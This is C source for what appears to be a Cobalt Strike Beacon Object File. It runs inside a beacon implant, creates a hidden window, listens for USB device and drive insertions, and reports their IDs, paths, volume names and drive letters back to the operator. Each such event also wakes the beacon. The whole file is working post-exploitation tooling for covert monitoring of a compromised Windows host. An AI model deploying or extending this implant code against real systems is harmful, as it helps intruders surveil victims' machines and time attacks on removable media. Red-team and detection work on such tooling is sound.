#include <windows.h>
#include <dbt.h>
#include "beacon.h"
#include "common.h"

CHAR GetDriveLetter(DWORD unitmask) {
    for (INT i = 0; i < 26; i++) {
        if (unitmask & (1 << i))
            return (CHAR)('A' + i);
    }
    return 0;
}

VOID ParseDevicePath(LPCSTR devicePath, PWORD vid, PWORD pid) {
    *vid = 0;
    *pid = 0;

    LPCSTR p = MSVCRT$strstr(devicePath, "VID_");
    if (p) {
        p += 4;
        WORD v = 0;
        for (INT i = 0; i < 4; i++) {
            CHAR c = p[i];
            v <<= 4;
            if (c >= '0' && c <= '9')      v |= c - '0';
            else if (c >= 'A' && c <= 'F') v |= c - 'A' + 10;
            else if (c >= 'a' && c <= 'f') v |= c - 'a' + 10;
        }
        *vid = v;
    }

    p = MSVCRT$strstr(devicePath, "PID_");
    if (p) {
        p += 4;
        WORD v = 0;
        for (INT i = 0; i < 4; i++) {
            CHAR c = p[i];
            v <<= 4;
            if (c >= '0' && c <= '9')      v |= c - '0';
            else if (c >= 'A' && c <= 'F') v |= c - 'A' + 10;
            else if (c >= 'a' && c <= 'f') v |= c - 'a' + 10;
        }
        *pid = v;
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    if (msg != WM_DEVICECHANGE)
        return USER32$DefWindowProcA(hwnd, msg, wParam, lParam);

    PDEV_BROADCAST_HDR pHdr = (PDEV_BROADCAST_HDR)lParam;
    if (!pHdr)
        return USER32$DefWindowProcA(hwnd, msg, wParam, lParam);

    BOOL deviceConnected = FALSE;
    switch (pHdr->dbch_devicetype) {
        case DBT_DEVTYP_DEVICEINTERFACE: {
            PDEV_BROADCAST_DEVICEINTERFACE_A pDev = (PDEV_BROADCAST_DEVICEINTERFACE_A)lParam;
            WORD vid = 0, pid = 0;
            ParseDevicePath(pDev->dbcc_name, &vid, &pid);

            if (wParam == DBT_DEVICEARRIVAL) {
                BeaconPrintf(CALLBACK_OUTPUT, "[+] USB Device Connected:\n\tVID:  %04X\n\tPID:  %04X\n\tPath: %s\n", vid, pid, pDev->dbcc_name);
                deviceConnected = TRUE;
            } else if (wParam == DBT_DEVICEREMOVECOMPLETE) {
                BeaconPrintf(CALLBACK_OUTPUT, "[-] USB Device Disconnected:\n\tVID: %04X\n\tPID: %04X\n", vid, pid);
                deviceConnected = TRUE;
            }
            break;
        }

        case DBT_DEVTYP_VOLUME: {
            if (wParam == DBT_DEVICEARRIVAL) {
                PDEV_BROADCAST_VOLUME pVol = (PDEV_BROADCAST_VOLUME)lParam;
                CHAR driveLetter = GetDriveLetter(pVol->dbcv_unitmask);
                CHAR rootPath[4] = { driveLetter, ':', '\\', 0 };
                CHAR volumeName[MAX_PATH];
                MSVCRT$memset(volumeName, 0, sizeof(volumeName));
                KERNEL32$GetVolumeInformationA(rootPath, volumeName, MAX_PATH, NULL, NULL, NULL, NULL, 0);
                BeaconPrintf(CALLBACK_OUTPUT, "[+] USB Drive Connected:\n\tDrive Name:   %s\n\tDrive Letter: %c:\\\n", volumeName, driveLetter);
                deviceConnected = TRUE;
            }
            break;
        }
    }

    if (deviceConnected)
        BeaconWakeup();

    return USER32$DefWindowProcA(hwnd, msg, wParam, lParam);
}

/*
    Entry point
*/
VOID go(char* args, int argc) {
    
    datap parser; 
    HANDLE hStop = BeaconGetStopJobEvent();
    
    BeaconDataParse(&parser, args, argc); 
    char* className = BeaconDataExtract(&parser, NULL); 
    
    WNDCLASSEXA wc;
    HINSTANCE hInstance = KERNEL32$GetModuleHandleA(NULL);
    MSVCRT$memset(&wc, 0, sizeof(wc));
    wc.cbSize        = sizeof(WNDCLASSEXA);
    wc.lpfnWndProc   = WndProc;
    wc.hInstance     = hInstance;
    wc.lpszClassName = className;

    if (!USER32$RegisterClassExA(&wc)) {
        if (KERNEL32$GetLastError() != ERROR_CLASS_ALREADY_EXISTS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] RegisterClassExA failed: %lu\n", KERNEL32$GetLastError());
            return;
        }
    }

    // Create hidden top-level window
    HWND hwnd = USER32$CreateWindowExA(0, className, NULL, 0, 0, 0, 0, 0, NULL, NULL, hInstance, NULL);
    if (!hwnd) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateWindowExA failed: %lu\n", KERNEL32$GetLastError());
        USER32$UnregisterClassA(className, hInstance);
        return;
    }

    // Register for USB device notifications
    DEV_BROADCAST_DEVICEINTERFACE_A filter;
    MSVCRT$memset(&filter, 0, sizeof(filter));
    filter.dbcc_size       = sizeof(filter);
    filter.dbcc_devicetype = DBT_DEVTYP_DEVICEINTERFACE;
    filter.dbcc_classguid  = USB_DEVICE_GUID;

    HDEVNOTIFY hNotify = USER32$RegisterDeviceNotificationA(hwnd, &filter, DEVICE_NOTIFY_WINDOW_HANDLE);
    if (!hNotify) {
        BeaconPrintf(CALLBACK_ERROR, "[-] RegisterDeviceNotificationA failed: %lu\n", KERNEL32$GetLastError());
        USER32$DestroyWindow(hwnd);
        USER32$UnregisterClassA(className, hInstance);
        return;
    }

    do {
        DWORD wait = USER32$MsgWaitForMultipleObjects(1, &hStop, FALSE, INFINITE, QS_ALLINPUT);
        if (wait == WAIT_OBJECT_0)
            break;

        MSG msg;
        while (USER32$PeekMessageA(&msg, NULL, 0, 0, PM_REMOVE))
            USER32$DispatchMessageA(&msg);
    } while (TRUE);

    // Cleanup 
    USER32$UnregisterDeviceNotification(hNotify);
    USER32$DestroyWindow(hwnd);
    USER32$UnregisterClassA(className, hInstance);

    BeaconPrintf(CALLBACK_OUTPUT, "[*] BOF execution completed.\n");
    return; 
}
